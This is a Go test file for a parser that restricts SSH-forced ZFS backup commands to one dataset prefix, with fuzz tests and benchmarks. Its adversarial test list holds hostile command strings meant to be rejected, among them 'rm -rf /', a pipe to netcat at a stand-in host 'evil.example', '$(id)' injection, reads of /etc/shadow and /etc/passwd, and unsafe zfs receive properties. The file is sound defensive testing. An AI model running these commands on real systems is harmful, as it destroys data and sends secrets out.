package main

import (
	"bytes"
	"crypto/sha256"
	"encoding/hex"
	"encoding/json"
	"fmt"
	"os"
	"path/filepath"
	"slices"
	"strings"
	"sync"
	"sync/atomic"
	"testing"
)

func TestSecurityAdversarialCommands(t *testing.T) {
	prefix := "tank/backups/alice"

	attackCommands := []string{
		// Empty / control-byte / metacharacter injection attempts
		"",
		"   \t  ",
		"zfs list tank/backups/alice\x00",
		"zfs list tank/backups/alice\x1b[31m",
		"zfs list tank/backups/alice\x7f",
		"zfs list tank/backups/alice\nrm -rf /",
		"zfs list tank/backups/alice\rchmod 777 /",
		"zfs list tank/backups/alice; id",
		"zfs list tank/backups/alice | nc evil.example 4444",
		"zfs list tank/backups/alice & whoami",
		"zfs list tank/backups/alice $(id)",
		"zfs list tank/backups/alice `id`",
		"zfs list tank/backups/alice > /tmp/pwn",
		"zfs list tank/backups/alice < /etc/shadow",
		`zfs list 'tank/backups/alice`,
		`zfs list 'tank/backups/alice'extra`,
		`zfs list tank/'backups'/alice`,
		`zfs list ''`,
		`zfs list 'tank/backups/bob'`,
		`zfs list 'tank/backups/alice; id'`,
		`zfs list "tank/backups/alice"`,
		`zfs list tank/backups/alice\`,

		// Wrapper / non-zfs binary bypass attempts
		"sudo zfs list tank/backups/alice",
		"env zfs list tank/backups/alice",
		"sh -c 'zfs list tank/backups/alice'",
		"/bin/sh -c id",
		"zpool destroy tank",
		"command -v sh",
		"command -v /bin/bash",
		"uname -a",

		// Dataset prefix & path traversal spoofing
		"zfs receive -u tank/backups/alice2",
		"zfs receive -u tank/backups/alice-evil",
		"zfs receive -u tank/backups/alice_other/ds",
		"zfs receive -u tank/backups/alice/../bob",
		"zfs receive -u tank/backups/bob",
		"zfs receive -u tank/backups",
		"zfs receive -u /tank/backups/alice",
		"zfs receive -u tank/backups/alice/",
		"zfs receive -u -tank/backups/alice",
		"zfs receive -u tank/backups/alice@",
		"zfs receive -u tank/backups/alice@a@b",
		"zfs list tank/backups/alice/../../etc/passwd",

		// Destructive or privileged ZFS subcommands
		"zfs destroy tank/backups/alice@s1",
		"zfs destroy -r tank/backups/alice",
		"zfs rollback -r tank/backups/alice@s1",
		"zfs rename tank/backups/alice tank/backups/alice2",
		"zfs clone tank/backups/alice@s1 tank/backups/alice/clone",
		"zfs promote tank/backups/alice/clone",
		"zfs set mountpoint=/etc tank/backups/alice",
		"zfs inherit mountpoint tank/backups/alice",
		"zfs allow zz-alice destroy tank/backups/alice",
		"zfs unallow zz-alice tank/backups/alice",
		"zfs hold tag tank/backups/alice@s1",
		"zfs release zz_immutable tank/backups/alice@s1",
		"zfs snapshot tank/backups/alice@evil",
		"zfs bookmark tank/backups/alice@s1 tank/backups/alice#bm",
		"zfs redact tank/backups/alice@s1 bm",
		"zfs load-key tank/backups/alice",
		"zfs change-key tank/backups/alice",
		"zfs mount tank/backups/alice",
		"zfs umount tank/backups/alice",
		"zfs share tank/backups/alice",
		"zfs upgrade tank/backups/alice",

		// Dangerous -o / -x receive property overrides and disallowed get/list properties
		"zfs get keylocation tank/backups/alice",
		"zfs get all tank/backups/alice",
		"zfs get -o value,bogus used tank/backups/alice",
		"zfs list -H -o keylocation tank/backups/alice",
		"zfs list -H -o all tank/backups/alice",
		"zfs list -H -o custom:secret tank/backups/alice",
		"zfs list -s keylocation tank/backups/alice",
		"zfs list -S keylocation tank/backups/alice",
		"zfs list -t bogus tank/backups/alice",
		"zfs list -d -1 tank/backups/alice",
		"zfs receive -u -o copies=2 tank/backups/alice",
		"zfs receive -u -o dedup=on tank/backups/alice",
		"zfs receive -u -o sync=always tank/backups/alice",
		"zfs receive -u -o logbias=throughput tank/backups/alice",
		"zfs receive -u -o primarycache=none tank/backups/alice",
		"zfs receive -u -o secondarycache=none tank/backups/alice",
		"zfs receive -u -o mountpoint=/ tank/backups/alice",
		"zfs receive -u -o mountpoint=/tmp/pwn tank/backups/alice",
		"zfs receive -u -o canmount=on tank/backups/alice",
		"zfs receive -u -o canmount=noauto tank/backups/alice",
		"zfs receive -u -o exec=on tank/backups/alice",
		"zfs receive -u -o setuid=on tank/backups/alice",
		"zfs receive -u -o devices=on tank/backups/alice",
		"zfs receive -u -o readonly=off tank/backups/alice",
		"zfs receive -u -o quota=none tank/backups/alice",
		"zfs receive -u -o refquota=100G tank/backups/alice",
		"zfs receive -u -o sharenfs=on tank/backups/alice",
		"zfs receive -u -o sharesmb=on tank/backups/alice",
		"zfs receive -u -o overlay=on tank/backups/alice",
		"zfs receive -u -o compression tank/backups/alice",
		"zfs receive -u -x setuid tank/backups/alice",
		"zfs receive -u -x exec tank/backups/alice",
		"zfs receive -u -x devices tank/backups/alice",
	}

	for i, cmd := range attackCommands {
		for _, allowSend := range []bool{true, false} {
			if spec, err := parseAllowedCommand(cmd, prefix, allowSend); err == nil {
				t.Fatalf("case #%d (%q, allowSend=%v) unexpectedly accepted: %+v", i, cmd, allowSend, spec)
			}
		}
	}
}

func TestConcurrentReceiptWrites(t *testing.T) {
	receiptDir := t.TempDir()
	const workers = 20

	var wg sync.WaitGroup
	errs := make(chan error, workers)
	expectedHashes := make(map[string]int64, workers)
	var mu sync.Mutex

	for i := 0; i < workers; i++ {
		payload := []byte(fmt.Sprintf("zfs-stream-payload-%02d-%s", i, strings.Repeat("Z", 64+i)))
		sum := sha256.Sum256(payload)
		hexSum := hex.EncodeToString(sum[:])
		mu.Lock()
		expectedHashes[hexSum] = int64(len(payload))
		mu.Unlock()

		wg.Add(1)
		go func(data []byte) {
			defer wg.Done()
			var stdout, stderr bytes.Buffer
			fr := &fakeRunner{usedOut: "0\n"}
			err := run(config{
				DatasetPrefix: "tank/backups/alice",
				QuotaBytes:    1 << 20,
				ReceiptDir:    receiptDir,
				OriginalCmd:   "zfs receive -s tank/backups/alice/nas1",
			}, bytes.NewReader(data), &stdout, &stderr, fr)
			if err != nil {
				errs <- err
			}
		}(payload)
	}
	wg.Wait()
	close(errs)
	for err := range errs {
		t.Fatalf("concurrent run error: %v", err)
	}

	entries, err := os.ReadDir(receiptDir)
	if err != nil {
		t.Fatalf("read receipt dir: %v", err)
	}
	var jsonlFiles []string
	var lockFiles []string
	for _, e := range entries {
		if strings.HasSuffix(e.Name(), ".jsonl") {
			jsonlFiles = append(jsonlFiles, e.Name())
		} else if strings.HasSuffix(e.Name(), ".lock") {
			lockFiles = append(lockFiles, e.Name())
		}
	}
	if len(jsonlFiles) != 1 || len(lockFiles) != 1 {
		t.Fatalf("expected 1 receipt JSONL and 1 .lock file, got jsonl=%v lock=%v", jsonlFiles, lockFiles)
	}
	raw, err := os.ReadFile(filepath.Join(receiptDir, jsonlFiles[0]))
	if err != nil {
		t.Fatal(err)
	}
	lines := strings.Split(strings.TrimSpace(string(raw)), "\n")
	if len(lines) != workers {
		t.Fatalf("expected %d JSONL lines, got %d:\n%s", workers, len(lines), string(raw))
	}
	seen := make(map[string]bool, workers)
	for _, line := range lines {
		var r receipt
		if err := json.Unmarshal([]byte(line), &r); err != nil {
			t.Fatalf("corrupt JSONL line %q: %v", line, err)
		}
		wantBytes, ok := expectedHashes[r.StreamSHA256]
		if !ok || r.BytesIn != wantBytes || r.ExitCode != 0 {
			t.Fatalf("unexpected receipt %+v", r)
		}
		seen[r.StreamSHA256] = true
	}
	if len(seen) != workers {
		t.Fatalf("expected %d unique receipt hashes, got %d", workers, len(seen))
	}
}

func FuzzParseAllowedCommand(f *testing.F) {
	seeds := []string{
		"zfs receive -s tank/backups/alice/nas",
		"zfs recv -u -o mountpoint=none -o compression=zstd tank/backups/alice",
		"zfs list -H -t snapshot -s creation tank/backups/alice/sub",
		"zfs get -H -o value used tank/backups/alice",
		"zfs holds -H -r tank/backups/alice@s1",
		"zfs send -w -i tank/backups/alice@s1 tank/backups/alice@s2",
		"command -v zstd",
		"uname -s",
		"zfs destroy tank/backups/alice@s1",
		"zfs receive -o exec=on tank/backups/alice",
		"zfs list tank/backups/alice/../bob; id",
	}
	for _, s := range seeds {
		f.Add(s, true)
		f.Add(s, false)
	}

	prefix := "tank/backups/alice"
	f.Fuzz(func(t *testing.T, cmd string, allowSend bool) {
		spec, err := parseAllowedCommand(cmd, prefix, allowSend)
		if err != nil {
			return
		}
		// Security invariants for any accepted command:
		if strings.ContainsAny(cmd, ";&|`$><\\\"") {
			t.Fatalf("accepted command with shell metacharacters: %q", cmd)
		}
		for i := 0; i < len(cmd); i++ {
			if (cmd[i] < 0x20 && cmd[i] != '\t') || cmd[i] == 0x7f {
				t.Fatalf("accepted command with control byte: %q", cmd)
			}
		}
		switch spec.Kind {
		case "command_v", "uname", "echo_n", "exit":
			return
		case "zfs_receive":
			if !spec.IsReceive || !slices.Contains(spec.Args, "-u") {
				t.Fatalf("zfs_receive missing IsReceive or forced -u: %+v", spec)
			}
		case "zfs_receive_abort":
			if spec.IsReceive || !slices.Contains(spec.Args, "-A") {
				t.Fatalf("zfs_receive_abort invalid spec: %+v", spec)
			}
		case "zfs_send":
			if !allowSend {
				t.Fatalf("accepted zfs_send while allowSend=false: %q", cmd)
			}
		}
		if !slices.Contains(spec.Args, "--") {
			t.Fatalf("accepted zfs command missing '--' separator: %+v", spec)
		}
		for _, a := range spec.Args {
			if strings.Contains(a, "'") {
				t.Fatalf("accepted zfs arg still contains single quote: %q", a)
			}
		}
		ds, _, _ := strings.Cut(spec.Target, "@")
		if ds != prefix && !strings.HasPrefix(ds, prefix+"/") {
			t.Fatalf("target escaped prefix %q: target=%q cmd=%q", prefix, spec.Target, cmd)
		}
	})
}

func FuzzDatasetInPrefix(f *testing.F) {
	f.Add("tank/backups/alice/sub@snap1", "tank/backups/alice", true)
	f.Add("tank/backups/alice_other", "tank/backups/alice", true)
	f.Add("tank/backups/alice/../bob", "tank/backups/alice", false)

	f.Fuzz(func(t *testing.T, target, prefix string, allowSnap bool) {
		if !isSafeDatasetPath(prefix) {
			return
		}
		if !datasetInPrefix(target, prefix, allowSnap) {
			return
		}
		if !allowSnap && strings.Contains(target, "@") {
			t.Fatalf("snapshot accepted with allowSnap=false: %q", target)
		}
		if strings.Contains(target, "..") {
			t.Fatalf("dot-dot traversal accepted: %q", target)
		}
		ds, _, _ := strings.Cut(target, "@")
		if ds != prefix && !strings.HasPrefix(ds, prefix+"/") {
			t.Fatalf("dataset %q outside prefix %q", ds, prefix)
		}
	})
}

func FuzzIsSafeReceiveOption(f *testing.F) {
	for _, s := range []string{"mountpoint=none", "mountpoint=/etc", "canmount=off", "canmount=on", "exec=on", "compression=zstd", "noequals"} {
		f.Add(s)
	}
	f.Fuzz(func(t *testing.T, opt string) {
		if !isSafeReceiveOption(opt) {
			return
		}
		prop, val, ok := strings.Cut(opt, "=")
		if !ok || prop == "" || val == "" {
			t.Fatalf("accepted malformed option: %q", opt)
		}
		if (prop == "mountpoint" && val != "none") ||
			(prop == "canmount" && val != "off") ||
			(prop == "readonly" && val != "on") ||
			prop == "exec" || prop == "setuid" || prop == "devices" || prop == "quota" ||
			prop == "copies" || prop == "dedup" || prop == "sync" ||
			prop == "logbias" || prop == "primarycache" || prop == "secondarycache" {
			t.Fatalf("accepted dangerous receive property: %q", opt)
		}
	})
}

func BenchmarkParseAllowedCommand(b *testing.B) {
	cmd := "zfs receive -s -o compression=zstd -x mountpoint tank/backups/alice/nas1"
	for i := 0; i < b.N; i++ {
		if _, err := parseAllowedCommand(cmd, "tank/backups/alice", true); err != nil {
			b.Fatal(err)
		}
	}
}

func BenchmarkLimitedCountingReader(b *testing.B) {
	payload := bytes.Repeat([]byte("A"), 32*1024)
	buf := make([]byte, 4096)
	b.SetBytes(int64(len(payload)))
	b.ResetTimer()
	for i := 0; i < b.N; i++ {
		var cnt atomic.Int64
		r := &limitedCountingReader{
			r:     bytes.NewReader(payload),
			count: &cnt,
			limit: uint64(len(payload)),
		}
		for {
			_, err := r.Read(buf)
			if err != nil {
				break
			}
		}
	}
}
